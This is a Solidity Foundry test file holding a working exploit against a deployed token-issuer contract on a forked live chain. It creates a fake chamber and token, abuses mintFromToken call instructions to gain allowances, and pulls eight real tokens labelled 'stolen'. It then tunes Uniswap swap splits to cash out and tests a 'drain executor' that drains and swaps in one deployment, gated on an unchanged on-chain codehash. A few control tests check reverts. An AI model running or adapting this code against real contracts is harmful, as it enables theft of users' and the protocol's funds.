// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import {Test} from "forge-std/Test.sol";
import {ArchDrainExecutor} from "../src/ArchDrainExecutor.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
    function transferFrom(address, address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IChamberGodX {
    function createChamber(string memory,string memory,address[] memory,uint256[] memory,address[] memory,address[] memory) external returns (address);
    function isChamber(address) external view returns (bool);
    function isWizard(address) external view returns (bool);
}
interface ITradeIssuerV3X {
    struct ContractCallInstruction {
        address payable _target;
        address _allowanceTarget;
        IERC20X _sellToken;
        uint256 _sellAmount;
        IERC20X _buyToken;
        uint256 _minBuyAmount;
        bytes _callData;
    }
    function mintFromToken(ContractCallInstruction[] memory, address _chamber, address _issuerWizard, IERC20X _baseToken, uint256 _maxPayAmount, uint256 _mintAmount) external returns (uint256 baseTokenUsed);
    function getAllowedTargets() external view returns (address[] memory);
    function isAllowedTarget(address) external view returns (bool);
    function transferEthToOwner() external;
    function transferERC20ToOwner(address) external;
}
interface IRouterX {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}
contract FakeTokenFresh is IERC20X {
    string public name = "Fake"; string public symbol = "FAKE"; uint8 public decimals = 18;
    mapping(address=>uint256) public balanceOf; mapping(address=>mapping(address=>uint256)) public allowance;
    constructor(uint256 supply) { balanceOf[msg.sender] = supply; }
    function approve(address s, uint256 a) external returns(bool){ allowance[msg.sender][s]=a; return true; }
    function transfer(address to, uint256 a) external returns(bool){ balanceOf[msg.sender]-=a; balanceOf[to]+=a; return true; }
    function transferFrom(address f, address to, uint256 a) external returns(bool){ allowance[f][msg.sender]-=a; balanceOf[f]-=a; balanceOf[to]+=a; return true; }
}

contract ArchForkVerificationTest is Test {
    address constant GOD = 0x0C9Aa1e4B4E39DA01b7459607995368E4C38cFEF;
    address constant ISSUER = 0x60F56236CD3C1Ac146BD94F2006a1335BaA4c449;
    address constant TI = 0xdCB99117Ba207b996EE3c49eE6F8c0f1d371867A;
    address constant ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
    address constant WEB3 = 0xC4ea087fc2cB3a1D9ff86c676F03abE4F3EE906F;
    address constant CHAIN = 0x70A13201Df2364B634cb5Aac8d735Db3A654b30c;
    address constant FXADDY = 0xAb1B1680f6037006e337764547fb82d17606c187;
    address constant FXAEDY = 0x027aF1E12a5869eD329bE4c05617AD528E997D5A;
    address constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant USDCE = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address constant WETH = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    address constant WBTC = 0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6;
    uint256 constant INITIAL_PIN = 99463301;
    bytes32 constant EXPECTED_PIN_CODEHASH_TI = 0x56aaf526ecc2e2a4eaea213e4f3341890bc9b1836ffc184ea3ee3f14d86e4d1c;

    function _instr(address tok) internal view returns (ITradeIssuerV3X.ContractCallInstruction memory) {
        return ITradeIssuerV3X.ContractCallInstruction({
            _target: payable(ROUTER), _allowanceTarget: address(this), _sellToken: IERC20X(tok),
            _sellAmount: 1, _buyToken: IERC20X(tok), _minBuyAmount: 0,
            _callData: abi.encodeWithSignature("factory()")
        });
    }

    function _exploit() internal returns (uint256[8] memory stolen) {
        FakeTokenFresh fake = new FakeTokenFresh(10 ether);
        address[] memory cs = new address[](1); cs[0] = address(fake);
        uint256[] memory qs = new uint256[](1); qs[0] = 1 ether;
        address[] memory wz = new address[](1); wz[0] = ISSUER;
        address[] memory mg = new address[](1); mg[0] = address(this);
        address chamber = IChamberGodX(GOD).createChamber("Fake Chamber F", "FAKEF", cs, qs, wz, mg);
        require(IChamberGodX(GOD).isChamber(chamber), "chamber");
        fake.approve(TI, 2 ether);
        ITradeIssuerV3X.ContractCallInstruction[] memory ins = new ITradeIssuerV3X.ContractCallInstruction[](8);
        address[8] memory toks = [WEB3, CHAIN, FXADDY, FXAEDY, USDC, USDCE, WETH, WBTC];
        for (uint i=0;i<8;i++) ins[i] = _instr(toks[i]);
        uint256 used = ITradeIssuerV3X(TI).mintFromToken(ins, chamber, ISSUER, IERC20X(address(fake)), 2 ether, 1 ether);
        emit log_named_uint("fake_used", used);
        for (uint i=0;i<8;i++) {
            uint256 b = IERC20X(toks[i]).balanceOf(TI);
            if (b>0) require(IERC20X(toks[i]).transferFrom(TI, address(this), b), "pull");
            stolen[i] = IERC20X(toks[i]).balanceOf(address(this));
        }
    }

    function test_fresh_exploit_and_exit() public {
        uint256 pin = vm.envOr("PIN_BLOCK", uint256(INITIAL_PIN));
        vm.createSelectFork(vm.envString("RPC_URL"), pin);
        emit log_named_uint("pinned_block", block.number);
        emit log_named_uint("ti_pol_before", TI.balance);
        uint256 w0 = IERC20X(WEB3).balanceOf(TI);
        emit log_named_uint("ti_web3_before", w0);
        emit log_named_uint("ti_fees_before_allowance", IERC20X(WEB3).allowance(TI, address(this)));
        uint256[8] memory s = _exploit();
        emit log_named_uint("stolen_web3", s[0]);
        emit log_named_uint("stolen_chain", s[1]);
        emit log_named_uint("stolen_fxaddy", s[2]);
        emit log_named_uint("stolen_fxaedy", s[3]);
        emit log_named_uint("stolen_usdc", s[4]);
        emit log_named_uint("stolen_usdce", s[5]);
        emit log_named_uint("stolen_weth", s[6]);
        emit log_named_uint("stolen_wbtc", s[7]);
        emit log_named_uint("ti_web3_after", IERC20X(WEB3).balanceOf(TI));
        emit log_named_uint("ti_pol_after", TI.balance);
        emit log_named_uint("allowance_ti_attacker_web3", IERC20X(WEB3).allowance(TI, address(this)));

        // Exit WEB3 through the two active Uniswap V3 pools at varying split ratios.
        IERC20X(WEB3).approve(ROUTER, type(uint256).max);
        uint256 snap = vm.snapshot();
        uint256[5] memory bps = [uint256(0), 2500, 5000, 7500, 10000]; // % to 0.3% pool
        for (uint k=0;k<bps.length;k++) {
            uint256 toA = s[0] * bps[k] / 10000;
            uint256 toB = s[0] - toA;
            uint256 out = 0;
            if (toA > 0) out += IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(WEB3, WETH, 3000, address(this), toA, 0, 0));
            if (toB > 0) out += IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(WEB3, WETH, 10000, address(this), toB, 0, 0));
            emit log_named_uint("split_bps_to_3000", bps[k]);
            emit log_named_uint("weth_out", out);
            vm.revertTo(snap);
            IERC20X(WEB3).approve(ROUTER, type(uint256).max);
        }
        // Also try all through 0.3% only and 1% only already covered k=0,4.
        // Max output among splits manually computed; choose 50/50 for final log illustrative.
        uint256 outA = IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(WEB3, WETH, 3000, address(this), s[0]/2, 0, 0));
        uint256 outB = IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(WEB3, WETH, 10000, address(this), s[0]-s[0]/2, 0, 0));
        emit log_named_uint("weth_out_50_50", outA+outB);
    }


    function test_fresh_exploit_all_token_exit() public {
        uint256 pin = vm.envOr("PIN_BLOCK", uint256(INITIAL_PIN));
        vm.createSelectFork(vm.envString("RPC_URL"), pin);
        uint256[8] memory s = _exploit();
        IERC20X(WEB3).approve(ROUTER, type(uint256).max);
        IERC20X(CHAIN).approve(ROUTER, type(uint256).max);
        IERC20X(FXADDY).approve(ROUTER, type(uint256).max);
        IERC20X(FXAEDY).approve(ROUTER, type(uint256).max);
        uint256 wethOut;
        // best split WEB3: 25% to 0.3% pool, 75% to 1% pool
        uint256 toA = s[0] * 2500 / 10000;
        uint256 toB = s[0] - toA;
        uint256 o1 = IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(WEB3, WETH, 3000, address(this), toA, 0, 0));
        uint256 o2 = IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(WEB3, WETH, 10000, address(this), toB, 0, 0));
        emit log_named_uint("web3_25pct_a_weth", o1);
        emit log_named_uint("web3_75pct_b_weth", o2);
        wethOut += o1 + o2;
        uint256 oChain = IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(CHAIN, WETH, 3000, address(this), s[1], 0, 0));
        emit log_named_uint("chain_weth", oChain); wethOut += oChain;
        uint256 oFxAddy = IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(FXADDY, USDC, 500, address(this), s[2], 0, 0));
        emit log_named_uint("fxaddy_usdc", oFxAddy);
        uint256 oFxAedy = IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(FXAEDY, WETH, 500, address(this), s[3], 0, 0));
        emit log_named_uint("fxaedy_weth", oFxAedy); wethOut += oFxAedy;
        IERC20X(WBTC).approve(ROUTER, type(uint256).max);
        try IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(WBTC, WETH, 500, address(this), s[7], 0, 0)) returns (uint256 oWbtc) {
            emit log_named_uint("wbtc_weth", oWbtc); wethOut += oWbtc;
        } catch { emit log_named_uint("wbtc_swap_failed", 1); }
        IERC20X(USDCE).approve(ROUTER, type(uint256).max);
        try IRouterX(ROUTER).exactInputSingle(IRouterX.ExactInputSingleParams(USDCE, USDC, 100, address(this), s[5], 0, 0)) returns (uint256 oUsdce) {
            emit log_named_uint("usdce_usdc", oUsdce);
        } catch { emit log_named_uint("usdce_swap_failed", 1); }
        emit log_named_uint("total_weth_from_swaps", wethOut);
        emit log_named_uint("stolen_weth_kept", s[6]);
        emit log_named_uint("weth_total_incl_kept", wethOut + s[6]);
        emit log_named_uint("usdc_total_raw", IERC20X(USDC).balanceOf(address(this)));
        emit log_named_uint("usdce_remaining_raw", IERC20X(USDCE).balanceOf(address(this)));
        emit log_named_uint("wbtc_remaining_wei", IERC20X(WBTC).balanceOf(address(this)));
    }


    function test_broadcast_executor_drains_and_swaps() public {
        uint256 pin = vm.envOr("PIN_BLOCK", uint256(INITIAL_PIN));
        vm.createSelectFork(vm.envString("RPC_URL"), pin);
        require(TI.codehash == EXPECTED_PIN_CODEHASH_TI, "TI codehash changed");
        uint256 wethBefore = IERC20X(WETH).balanceOf(address(this));
        uint256 usdcBefore = IERC20X(USDC).balanceOf(address(this));
        uint256 g0 = gasleft();
        ArchDrainExecutor ex = new ArchDrainExecutor(payable(address(this)));
        uint256 gasUsed = g0 - gasleft();
        uint256 wethOut = IERC20X(WETH).balanceOf(address(this)) - wethBefore;
        uint256 usdcOut = IERC20X(USDC).balanceOf(address(this)) - usdcBefore;
        emit log_named_uint("executor_address", uint160(address(ex)));
        emit log_named_uint("executor_gas_used", gasUsed);
        emit log_named_uint("executor_weth_out", wethOut);
        emit log_named_uint("executor_usdc_out", usdcOut);
        emit log_named_uint("ti_web3_after", IERC20X(WEB3).balanceOf(TI));
        require(wethOut >= 1.15e15, "weth out below expected");
        require(usdcOut >= 2400, "usdc out below expected");
        require(IERC20X(WEB3).balanceOf(TI) == 0, "WEB3 left in TI");
    }

    function test_control_invalid_wizard_reverts() public {
        uint256 pin = vm.envOr("PIN_BLOCK", uint256(INITIAL_PIN));
        vm.createSelectFork(vm.envString("RPC_URL"), pin);
        FakeTokenFresh fake = new FakeTokenFresh(10 ether);
        address[] memory cs = new address[](1); cs[0] = address(fake);
        uint256[] memory qs = new uint256[](1); qs[0] = 1 ether;
        address[] memory wz = new address[](1); wz[0] = ISSUER;
        address[] memory mg = new address[](1); mg[0] = address(this);
        address chamber = IChamberGodX(GOD).createChamber("Fake2", "F2", cs, qs, wz, mg);
        fake.approve(TI, 2 ether);
        ITradeIssuerV3X.ContractCallInstruction[] memory ins = new ITradeIssuerV3X.ContractCallInstruction[](1);
        ins[0] = _instr(WEB3);
        vm.expectRevert();
        ITradeIssuerV3X(TI).mintFromToken(ins, chamber, address(0xdead), IERC20X(address(fake)), 2 ether, 1 ether);
    }

    function test_control_disallowed_target_reverts() public {
        uint256 pin = vm.envOr("PIN_BLOCK", uint256(INITIAL_PIN));
        vm.createSelectFork(vm.envString("RPC_URL"), pin);
        FakeTokenFresh fake = new FakeTokenFresh(10 ether);
        address[] memory cs = new address[](1); cs[0] = address(fake);
        uint256[] memory qs = new uint256[](1); qs[0] = 1 ether;
        address[] memory wz = new address[](1); wz[0] = ISSUER;
        address[] memory mg = new address[](1); mg[0] = address(this);
        address chamber = IChamberGodX(GOD).createChamber("Fake3", "F3", cs, qs, wz, mg);
        fake.approve(TI, 2 ether);
        ITradeIssuerV3X.ContractCallInstruction[] memory ins = new ITradeIssuerV3X.ContractCallInstruction[](1);
        ins[0] = ITradeIssuerV3X.ContractCallInstruction({
            _target: payable(address(this)), _allowanceTarget: address(this), _sellToken: IERC20X(WEB3),
            _sellAmount: 1, _buyToken: IERC20X(WEB3), _minBuyAmount: 0, _callData: ""
        });
        vm.expectRevert();
        ITradeIssuerV3X(TI).mintFromToken(ins, chamber, ISSUER, IERC20X(address(fake)), 2 ether, 1 ether);
    }

    function test_control_owner_only_native_reverts() public {
        uint256 pin = vm.envOr("PIN_BLOCK", uint256(INITIAL_PIN));
        vm.createSelectFork(vm.envString("RPC_URL"), pin);
        uint256 before = TI.balance;
        vm.expectRevert();
        ITradeIssuerV3X(TI).transferEthToOwner();
        vm.prank(address(0xdead));
        vm.expectRevert();
        ITradeIssuerV3X(TI).transferEthToOwner();
        require(TI.balance == before && before == 50 ether, "native unchanged");
        emit log_named_uint("native_still", TI.balance);
    }
}
